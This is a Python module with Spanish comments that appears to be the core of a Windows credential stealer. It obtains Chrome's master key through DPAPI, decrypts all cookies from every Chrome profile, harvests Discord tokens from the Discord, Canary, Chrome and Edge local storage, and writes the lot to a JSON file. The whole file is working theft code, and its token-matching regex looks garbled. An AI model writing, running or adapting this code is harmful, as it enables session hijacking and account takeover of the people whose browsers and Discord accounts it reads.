import os
import json
import base64
import sqlite3
import shutil
import re
import binascii
from win32crypt import CryptUnprotectData
from Crypto.Cipher import AES

def get_master_key(path):
    if not os.path.exists(path): return None
    try:
        with open(path, "r", encoding="utf-8") as f:
            local_state = json.loads(f.read())
        key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])[5:]
        return CryptUnprotectData(key, None, None, None, 0)[1]
    except: return None

def decrypt_value(buff, key):
    if not buff or not key: return ""
    try:
        iv = buff[3:15]
        payload = buff[15:]
        cipher = AES.new(key, AES.MODE_GCM, iv)
        decrypted = cipher.decrypt(payload)[:-16].decode()
        return decrypted
    except: return ""

def extraer_tokens_discord():
    tokens = []
    # Rutas expandidas para cubrir Canary y PTB
    paths = {
        'Discord': os.path.join(os.environ['APPDATA'], 'discord', 'Local Storage', 'leveldb'),
        'Discord Canary': os.path.join(os.environ['APPDATA'], 'discordcanary', 'Local Storage', 'leveldb'),
        'Chrome': os.path.join(os.environ['LOCALAPPDATA'], 'Google', 'Chrome', 'User Data', 'Default', 'Local Storage', 'leveldb'),
        'Edge': os.path.join(os.environ['LOCALAPPDATA'], 'Microsoft', 'Edge', 'User Data', 'Default', 'Local Storage', 'leveldb')
    }

    for name, path in paths.items():
        if not os.path.exists(path): continue
        for file_name in os.listdir(path):
            if not file_name.endswith(('.log', '.ldb')): continue
            try:
                with open(os.path.join(path, file_name), errors='ignore', mode='r') as f:
                    content = f.read()
                    # Regex mejorada para capturar tokens cifrados modernos
                    for token in re.findall(r"dQw4w9WgXcQ:[^.*['(.*)'\].*]{120}", content):
                        if token not in tokens: tokens.append(token)
            except: continue
    return tokens

def export_cookies_json(output_path):
    cookies_list = []
    user_data = os.path.join(os.environ['LOCALAPPDATA'], r'Google\Chrome\User Data')
    key_path = os.path.join(user_data, 'Local State')
    master_key = get_master_key(key_path)
    
    if not master_key: return False

    # Buscamos en Default y en perfiles numerados (Profile 1, 2, etc.)
    profiles = ['Default']
    if os.path.exists(user_data):
        profiles += [d for d in os.listdir(user_data) if d.startswith('Profile ')]

    for profile in profiles:
        db_path = os.path.join(user_data, profile, 'Network', 'Cookies')
        if not os.path.exists(db_path): continue

        temp_db = os.path.join(os.environ['TEMP'], f"sqlite_{profile.replace(' ', '')}.db")
        
        try:
            # Usamos copy para saltar bloqueos de lectura
            shutil.copy(db_path, temp_db)
            conn = sqlite3.connect(temp_db)
            cursor = conn.cursor()
            
            # Sin filtros (traemos TODO)
            cursor.execute("SELECT host_key, name, path, encrypted_value FROM cookies")
            
            for host, name, path, enc_val in cursor.fetchall():
                val = decrypt_value(enc_val, master_key)
                if val:
                    cookies_list.append({
                        "profile": profile,
                        "domain": host, 
                        "name": name, 
                        "path": path, 
                        "value": val
                    })
            
            conn.close()
            os.remove(temp_db)
        except: continue

    discord_tokens = extraer_tokens_discord()
    
    final_data = {
        "browser_cookies": cookies_list,
        "discord_tokens": discord_tokens,
        "total_count": len(cookies_list)
    }
    
    try:
        with open(output_path, "w", encoding="utf-8") as f:
            json.dump(final_data, f, indent=4)
        return True
    except: return False
